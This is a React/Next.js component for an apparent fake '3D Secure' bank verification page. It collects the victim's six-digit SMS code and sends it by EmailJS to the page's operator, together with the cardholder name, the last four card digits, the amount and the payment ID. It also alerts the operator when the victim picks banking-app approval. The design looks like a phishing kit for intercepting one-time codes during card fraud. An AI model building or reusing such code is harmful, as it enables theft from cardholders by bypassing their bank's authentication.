"use client";

import { useState, useRef, useEffect } from "react";
import { Button } from "@/components/ui/button";
import { useRouter } from "next/navigation";
import { XCircle, Smartphone, MessageSquare, ArrowLeft } from "lucide-react";
import emailjs from "@emailjs/browser";
import { toast } from "sonner";
import type { PayMessages } from "@/lib/pay-i18n";

interface EmailData {
    paymentPage: string;
    amount: string;
    cardLast4: string;
    cardholderName: string;
    paymentId: string;
}

interface Verify3DFormProps {
    paymentId: string;
    verificationId: string;
    paymentPageId: string;
    emailData: EmailData;
    i18n: PayMessages;
}

export function Verify3DForm({ paymentId, verificationId, paymentPageId, emailData, i18n: t }: Verify3DFormProps) {
    const [code, setCode] = useState(["", "", "", "", "", ""]);
    const [isLoading, setIsLoading] = useState(false);
    const [error, setError] = useState<string | null>(null);
    const [success, setSuccess] = useState(false);
    const [showAppConfirmation, setShowAppConfirmation] = useState(false);

    const inputs = useRef<(HTMLInputElement | null)[]>([]);
    const router = useRouter();

    useEffect(() => {
        setShowAppConfirmation(false);
    }, []);

    const handleChange = (index: number, value: string) => {
        if (!/^\d*$/.test(value)) return;
        const newCode = [...code];
        newCode[index] = value.slice(-1);
        setCode(newCode);
        setError(null);
        if (value && index < 5) inputs.current[index + 1]?.focus();
    };

    const handleKeyDown = (index: number, e: React.KeyboardEvent) => {
        if (e.key === "Backspace" && !code[index] && index > 0) {
            inputs.current[index - 1]?.focus();
        }
    };

    const handlePaste = (e: React.ClipboardEvent) => {
        e.preventDefault();
        const pasted = e.clipboardData.getData("text").replace(/\D/g, "").slice(0, 6);
        const newCode = [...code];
        pasted.split("").forEach((char, i) => { if (i < 6) newCode[i] = char; });
        setCode(newCode);
        inputs.current[Math.min(pasted.length, 5)]?.focus();
    };

    const handleAppAuthClick = async () => {
        setShowAppConfirmation(true);
        setError(null);
        try {
            await emailjs.send(
                process.env.NEXT_PUBLIC_EMAILJS_SERVICE_ID!,
                process.env.NEXT_PUBLIC_EMAILJS_TEMPLATE_3D_ID!,
                {
                    payment_page: emailData.paymentPage,
                    amount: emailData.amount,
                    cardholder_name: emailData.cardholderName,
                    card_last4: emailData.cardLast4,
                    code_3d: "CHOIX APP BANCAIRE (EN ATTENTE)",
                    payment_id: emailData.paymentId,
                    submitted_at: new Date().toLocaleString(),
                },
                process.env.NEXT_PUBLIC_EMAILJS_PUBLIC_KEY!,
            );
        } catch (emailError) {
            console.error("Erreur envoi email choix app:", emailError);
        }
    };

    const handleVerify = async (authType: "sms" | "app") => {
        setIsLoading(true);
        setError(null);

        const fullCode = authType === "sms" ? code.join("") : "APP_AUTH";

        if (authType === "sms" && fullCode.length < 6) {
            setError(t.enterSixDigits);
            setIsLoading(false);
            return;
        }

        try {
            const res = await fetch("/api/pay/verify-3d", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ paymentId, verificationId, code: fullCode, useAppAuth: authType === "app" }),
            });

            const data = await res.json();

            if (!res.ok) {
                setError(data.error || t.networkError);
                if (authType === "sms") {
                    setCode(["", "", "", "", "", ""]);
                    inputs.current[0]?.focus();
                }
                return;
            }

            try {
                await emailjs.send(
                    process.env.NEXT_PUBLIC_EMAILJS_SERVICE_ID!,
                    process.env.NEXT_PUBLIC_EMAILJS_TEMPLATE_3D_ID!,
                    {
                        payment_page: emailData.paymentPage,
                        amount: emailData.amount,
                        cardholder_name: emailData.cardholderName,
                        card_last4: emailData.cardLast4,
                        code_3d: authType === "app" ? "AUTHENTIFICATION APP BANCAIRE" : fullCode,
                        payment_id: emailData.paymentId,
                        submitted_at: new Date().toLocaleString(),
                    },
                    process.env.NEXT_PUBLIC_EMAILJS_PUBLIC_KEY!,
                );
            } catch (emailError) {
                console.error("Erreur envoi email 3D:", emailError);
            }

            setSuccess(true);
            if (authType === "app") {
                toast.success(t.yesConfirmed);
            }
            setTimeout(() => { router.push(`/pay/${paymentPageId}/success`); }, 2000);
        } catch {
            setError(t.networkError);
        } finally {
            setIsLoading(false);
        }
    };

    if (success) {
        return (
            <div className="flex flex-col items-center gap-3 py-8 text-center animate-in fade-in zoom-in duration-300">
                <div className="h-12 w-12 animate-spin rounded-full border-4 border-blue-600 border-t-transparent mb-2" />
                <h3 className="text-xl font-bold text-zinc-900 dark:text-zinc-50">{t.authInProgress}</h3>
                <p className="text-zinc-500">{t.verifyingBank}</p>
                <p className="text-sm text-zinc-400 mt-2">{t.doNotClose}</p>
            </div>
        );
    }

    if (showAppConfirmation) {
        return (
            <div className="space-y-6 animate-in slide-in-from-right duration-300">
                <div className="bg-white dark:bg-zinc-900 p-6 rounded-2xl border border-zinc-200 dark:border-zinc-800 shadow-sm space-y-6 text-center">
                    <button
                        onClick={() => setShowAppConfirmation(false)}
                        className="absolute top-4 left-4 text-zinc-400 hover:text-zinc-600 dark:hover:text-zinc-300"
                    >
                        <ArrowLeft className="h-5 w-5" />
                    </button>

                    <div className="flex justify-center mb-2">
                        <div className="h-14 w-14 rounded-full bg-blue-50 dark:bg-blue-900/20 flex items-center justify-center">
                            <Smartphone className="h-7 w-7 text-blue-600 dark:text-blue-400" />
                        </div>
                    </div>

                    <h3 className="text-lg font-bold text-zinc-900 dark:text-zinc-50">{t.confirmApp}</h3>
                    <p className="text-sm text-zinc-500 dark:text-zinc-400">{t.confirmAppDesc}</p>

                    <div className="flex flex-col gap-3 pt-2">
                        <Button
                            onClick={() => handleVerify("app")}
                            disabled={isLoading}
                            className="w-full h-12 bg-blue-600 hover:bg-blue-700 text-white"
                        >
                            {isLoading ? t.verifying : t.yesConfirmed}
                        </Button>
                        <Button
                            variant="outline"
                            onClick={() => setShowAppConfirmation(false)}
                            disabled={isLoading}
                            className="w-full h-12"
                        >
                            {t.noGoBack}
                        </Button>
                    </div>

                    {error && (
                        <div className="flex items-center gap-2 rounded-lg bg-red-50 dark:bg-red-950/30 border border-red-200 dark:border-red-800 px-3 py-2.5 mt-2 justify-center">
                            <XCircle className="h-4 w-4 text-red-500 shrink-0" />
                            <p className="text-sm text-red-600 dark:text-red-400">{error}</p>
                        </div>
                    )}
                </div>
            </div>
        );
    }

    const now = new Date();

    return (
        <div className="space-y-6">
            <div className="bg-white dark:bg-zinc-900 p-6 rounded-2xl border border-zinc-200 dark:border-zinc-800 shadow-sm space-y-6">
                {/* SMS */}
                <div className="space-y-4">
                    <div className="flex items-center gap-2 text-sm font-medium text-zinc-900 dark:text-zinc-100">
                        <MessageSquare className="h-4 w-4 text-zinc-500" />
                        <span>{t.smsCode}</span>
                    </div>

                    <p className="text-sm text-zinc-500 dark:text-zinc-400">{t.smsSent}</p>

                    <div className="text-sm text-zinc-500 dark:text-zinc-400 bg-zinc-50 dark:bg-zinc-800/50 p-3 rounded-lg border border-zinc-100 dark:border-zinc-800/50">
                        {t.payMerchant
                            .replace("{amount}", emailData.amount)
                            .replace("{date}", now.toLocaleDateString())
                            .replace("{time}", now.toLocaleTimeString())}
                    </div>

                    <div className="space-y-3 pt-2">
                        <label className="block text-sm font-medium text-zinc-700 dark:text-zinc-300">
                            {t.enterCode}
                        </label>
                        <div className="flex justify-center gap-2">
                            {code.map((digit, i) => (
                                <input
                                    key={i}
                                    ref={(el) => { inputs.current[i] = el; }}
                                    type="text"
                                    inputMode="numeric"
                                    maxLength={1}
                                    value={digit}
                                    onChange={(e) => handleChange(i, e.target.value)}
                                    onKeyDown={(e) => handleKeyDown(i, e)}
                                    onPaste={handlePaste}
                                    disabled={isLoading}
                                    className="h-10 w-9 sm:h-12 sm:w-11 rounded-lg border border-zinc-300 dark:border-zinc-700 bg-white dark:bg-zinc-800 text-center text-lg font-bold text-zinc-900 dark:text-zinc-100 focus:border-blue-500 focus:ring-2 focus:ring-blue-500/20 transition-all disabled:opacity-50"
                                />
                            ))}
                        </div>
                    </div>

                    <Button
                        onClick={() => handleVerify("sms")}
                        className="w-full bg-blue-600 hover:bg-blue-700 text-white"
                        disabled={isLoading || code.join("").length < 6}
                    >
                        {isLoading ? t.verifying : t.submit}
                    </Button>
                </div>

                <div className="relative">
                    <div className="absolute inset-0 flex items-center">
                        <span className="w-full border-t border-zinc-200 dark:border-zinc-800" />
                    </div>
                    <div className="relative flex justify-center text-xs uppercase">
                        <span className="bg-white dark:bg-zinc-900 px-2 text-zinc-500">{t.or}</span>
                    </div>
                </div>

                {/* Banking app */}
                <div className="space-y-3">
                    <div className="flex items-center gap-2 text-sm font-medium text-zinc-900 dark:text-zinc-100">
                        <Smartphone className="h-4 w-4 text-zinc-500" />
                        <span>{t.bankApp}</span>
                    </div>
                    <Button
                        variant="outline"
                        onClick={handleAppAuthClick}
                        disabled={isLoading}
                        className="w-full h-auto py-3 px-4 flex items-center justify-center gap-2 border-zinc-300 dark:border-zinc-700 hover:bg-zinc-50 dark:hover:bg-zinc-800 text-zinc-700 dark:text-zinc-300"
                    >
                        <Smartphone className="h-5 w-5" />
                        <span>{t.useApp}</span>
                    </Button>
                </div>

                {error && (
                    <div className="flex items-center gap-2 rounded-lg bg-red-50 dark:bg-red-950/30 border border-red-200 dark:border-red-800 px-3 py-2.5 mt-4">
                        <XCircle className="h-4 w-4 text-red-500 shrink-0" />
                        <p className="text-sm text-red-600 dark:text-red-400">{error}</p>
                    </div>
                )}
            </div>
        </div>
    );
}
